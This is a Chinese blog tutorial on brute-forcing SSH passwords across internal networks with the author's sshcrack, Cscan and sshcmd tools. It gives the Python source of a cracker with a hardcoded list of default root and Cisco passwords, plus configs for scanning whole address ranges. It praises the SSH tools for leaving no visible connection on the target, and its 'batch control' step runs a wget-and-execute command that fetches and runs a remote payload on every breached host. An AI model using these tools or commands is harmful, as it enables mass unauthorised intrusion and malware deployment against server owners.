## Cscan调用外部程序命令例子 批量SSH上控
<p><strong>0x000 前言</strong></p>
<p>sshcrack是一个命令行下的SSH密码爆破工具,适用于内渗中SSH密码检测</p>
<p>当然也可用于外网SSH密码爆破，支持Windows/Linux,其它系统未测。Tip1</p>
<p><span style="font-size: 18px;"><strong>0x001 目录</strong></span></p>
<p>1.sshcrack用法</p>
<p>2.Cscan批量扫描</p>
<p>3.连接SSH执行命令</p>
<p>4.sshcrack源码</p>
<p>5.SSH批量上控</p>
<p>6.工具下载</p>
<p><span style="font-size: 18px;"><strong>0x002 用法</strong></span></p>
<p><strong>指定SSH服务器密码检测</strong></p>
<div class="cnblogs_Highlighter">
<pre class="brush:csharp;gutter:true;">弱口令检测 (-crack 用户密码可随便写，因为帐密列表已写死)
C:\Users\K8team\Desktop\upload&gt;sshcrack.exe 192.168.1.106 22 root k8gege -crack
192.168.1.106 22 root toor LoginOK

单密码验证 (-test )
C:\Users\K8team\Desktop\upload&gt;sshcrack.exe 192.168.1.106 22 root toor -test
192.168.1.106 22 root toor LoginOK
</pre>
</div>
<p>&nbsp;</p>
<p><img src="https://img2018.cnblogs.com/blog/1463611/201906/1463611-20190610004145477-2124460023.png" alt="" /></p>
<p><strong>0x003 批量SSH服务器密码检测</strong></p>
<p>0.将Cscan.exe Cscan.ini sshcrack.exe放置同一目录</p>
<p>Cscan.ini内容如下</p>
<p>1.爆破弱口令(当前无密码或已获取多个帐密)</p>
<div class="cnblogs_Highlighter">
<pre class="brush:python;gutter:true;">[Cscan]
exe=sshcrack.exe
arg=$ip$ 22 "" "" -crack
</pre>
</div>
<p>2.验证一个已知密码（快速检测内网其它机器是否使用同一帐密）</p>
<div class="cnblogs_Highlighter">
<pre class="brush:python;gutter:true;">[Cscan]
exe=sshcrack.exe
arg=$ip$ 22 root k8gege -test
</pre>
</div>
<p>&nbsp;3.Cscan扫描单个C段/B段/A段机器</p>
<div class="cnblogs_Highlighter">
<pre class="brush:python;gutter:true;">cscan 192.168.1.108 (单个IP)
cscan 192.168.1.108/24 (C段)
cscan 192.168.1.108/16 (B段)
cscan 192.168.1.108/8  (A段)
</pre>
</div>
<p>4.Cscan批量IP/批量C段/批量B段扫描</p>
<p>新建 ip24.txt或ip16.tx或ip.txt 文件,然后输入Cscan即可(无需其它参数)</p>
<p>以下Cscan.ini不指定端口,因通过K8portscan识别出来非22端口</p>
<p>不指定端口意味着ip.txt里需要填写上对应SSH端口</p>
<p><img src="https://img2018.cnblogs.com/blog/1463611/201906/1463611-20190610005840479-71584706.png" alt="" /></p>
<p><span style="font-size: 18px;"><strong>0x004 连接SSH执行命令</strong></span></p>
<p><strong>1.sshshell交互式连接</strong></p>
<div class="cnblogs_code">
<pre>sshshell.exe <span style="color: #800080;">192.168.<span style="color: #800080;">1.106 <span style="color: #800080;">22 root toor</span></span></span></pre>
</div>
<p>sshshell.exe 单文件交互式SSH连接工具(优点类似putty可保持会话，缺点也类似putty保持连接)</p>
<p><img src="https://img2018.cnblogs.com/blog/1463611/201906/1463611-20190608170917753-1656638050.png" alt="" /></p>
<p><strong>2.sshcmd命令行非交互式</strong></p>
<p>优点都是执行完命令立即注销会话(即目标机看不到网络连接),内网渗透专用</p>
<p><img src="https://img2018.cnblogs.com/blog/1463611/201906/1463611-20190610010113753-524674406.png" alt="" /></p>
<p><strong>3.渗透专版SSH连接工具GUI版</strong></p>
<p>优点都是执行完命令立即注销会话(即目标机看不到网络连接)，渗透专用，内网可代理出来或外网SSH连接时用</p>
<p>当然也可用于日常VPS管理用，GUI版带文件管理，支持上传下载单个文件或整个目录</p>
<p><img src="https://img2018.cnblogs.com/blog/1463611/201906/1463611-20190608171838165-1459775119.png" alt="" /></p>
<p>&nbsp;</p>
<p><span style="font-size: 18px;"><strong>0x005 sshcrack源码</strong></span></p>
<p>建议密码写死,方便配合Cscan批量扫描,要不然每扫一台，sshcrack就读取一下密码列表，可能会影响批量效率。</p>
<p>以下是例子，大家可自行修改，根据自身项目添加对应密码字典，脚本还需完善，如跑出root密码后停止检测root用户或者不再爆破。</p>
<div class="cnblogs_Highlighter">
<pre class="brush:python;gutter:true;">#sshcrack 1.0
#author: k8gege
#https://www.cnblogs.com/k8gege
#https://github.com/k8gege
import paramiko
import sys
import logging

ssh = paramiko.SSHClient()
ssh.set_missing_host_key_policy(paramiko.AutoAddPolicy())
logging.raiseExceptions=False
def checkSSH(host,port,user,pwd):
	try:
		ssh.connect(host,port,user,pwd)
		print host+' '+port+' '+user+' '+pwd+' LoginOK'
	except:
		pass
host=sys.argv[1]
port=sys.argv[2]
user=sys.argv[3]
pwd=sys.argv[4]
type=sys.argv[5]
if type=='-test':
	checkSSH(host,port,user,pwd)
elif type=='-crack':
	checkSSH(host,port,'root','123456')
	checkSSH(host,port,'root','cisco')
	checkSSH(host,port,'root','Cisco')
	checkSSH(host,port,'admin','123456')
	checkSSH(host,port,'cisco','123456')
	checkSSH(host,port,'cisco','cisco')
	checkSSH(host,port,'Cisco','Cisco')
	checkSSH(host,port,'cisco','cisco123')
	checkSSH(host,port,'admin','admin')
	checkSSH(host,port,'root','Admin')
	checkSSH(host,port,'root','toor')
	checkSSH(host,port,'root','Admin123')
	checkSSH(host,port,'root','system')
	checkSSH(host,port,'root','system123')
	checkSSH(host,port,'root','System')
	checkSSH(host,port,'root','System123')
	checkSSH(host,port,'root','Admin123!@#')
	checkSSH(host,port,'root','root123!@#')
	checkSSH(host,port,'root','root2019')
	checkSSH(host,port,'root','root2018')
	checkSSH(host,port,'root','root2017')
	checkSSH(host,port,'root','root2016')
	checkSSH(host,port,'root','root2015')
	checkSSH(host,port,'root','root2014')
	checkSSH(host,port,'root','root2013')
	checkSSH(host,port,'root','root2012')
else:
	checkSSH(host,port,user,pwd)
</pre>
</div>
<p><span style="font-size: 18px;"><strong>0x006 Linux批量上控</strong></span></p>
<p>通过调用sshcmd.exe可实现批量验证SSH密码或者批量上控</p>
<p>详见: <a href="https://www.cnblogs.com/k8gege/p/11161242.html" target="_blank">[教程]K8Cscan调用外部程序例子(Win/Linux批量上控)</a></p>
<p><strong>ip.txt内容</strong>&nbsp; 格式: IP 端口 用户 帐密</p>
<div class="cnblogs_Highlighter">
<pre class="brush:python;gutter:true;">192.168.1.8 22 root k8123456
192.168.1.100 444 root admin123
10.1.11.5 22 root p@walod
172.3.4.6 22 root test
</pre>
</div>
<p><strong>Cscan.ini内容</strong></p>
<div class="cnblogs_Highlighter">
<pre class="brush:python;gutter:true;">[Cscan]
exe=sshcmd.exe
arg=$ip$ "wget http://k8gege.github.io/poc.out&amp;&amp;./poc.out"
</pre>
</div>
<p><span style="font-size: 18px;"><strong>0x007 工具下载</strong></span></p>
<p><a href="https://github.com/k8gege/sshshell" target="_blank">https://github.com/k8gege/sshshell</a></p>
<p><a href="https://github.com/k8gege/K8tools" target="_blank">https://github.com/k8gege/K8tools</a></p>
<p><a href="https://github.com/k8gege/K8CScan" target="_blank">https://github.com/k8gege/K8CScan</a></p>
<p>&nbsp;</p>
<p><strong>Tip1: Python写的程序一定跨平台？</strong></p>
<p>Python虽是跨平台语言,但不见得Python写的程序一定支持所有系统</p>
<p>支不支持主要是看写代码的人，比如有些依赖包仅Linux下或Win下可用</p>
<p>你直接调用人家的包，未做任何修改，你认为一定是跨平台吗？？？</p>
<p>就算是只用原生包写的功能,也不能保证完全兼容</p>
<p>有些功能针对于不同系统需做不同的处理</p>
<p>&nbsp;</p>
<p><strong>Tip2: SSH连接工具详细说明</strong></p>
<p><a id="cb_post_title_url" class="postTitle2" href="https://www.cnblogs.com/k8gege/p/10991264.html">[原创]内网渗透专用SSH连接工具sshcmd/sshshell/ssh密码破解以及Kali开启SSH</a></p>
<p><a href="https://www.cnblogs.com/k8gege/p/10991264.html" target="_blank">https://www.cnblogs.com/k8gege/p/10991264.html</a></p>
<p>&nbsp;</p>